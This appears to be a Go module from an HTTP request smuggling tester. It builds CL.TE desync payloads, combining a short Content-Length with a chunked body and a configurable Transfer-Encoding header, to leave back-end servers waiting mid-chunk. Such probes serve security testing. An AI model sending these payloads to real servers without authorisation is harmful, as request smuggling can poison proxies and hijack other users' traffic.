package payloads

import "github.com/R0X4R/smuggler/pkg"

// clteBody is a chunk that stops early, leaving a TE back-end waiting mid-chunk.
const clteBody = "1\r\nA\r\n0\r\n\r\n"

// CLTE sends clteBody under a short Content-Length with the plain chunked header.
func CLTE(t *pkg.Target, headers []string) []byte {
	return CLTEWith(t, headers, "Transfer-Encoding: chunked")
}

// CLTEWith sends clteBody under a short Content-Length and the given TE header.
func CLTEWith(t *pkg.Target, headers []string, te string) []byte {
	framing := "Content-Length: 4\r\n" + te + "\r\n"
	return []byte(head(t, headers, framing) + clteBody)
}
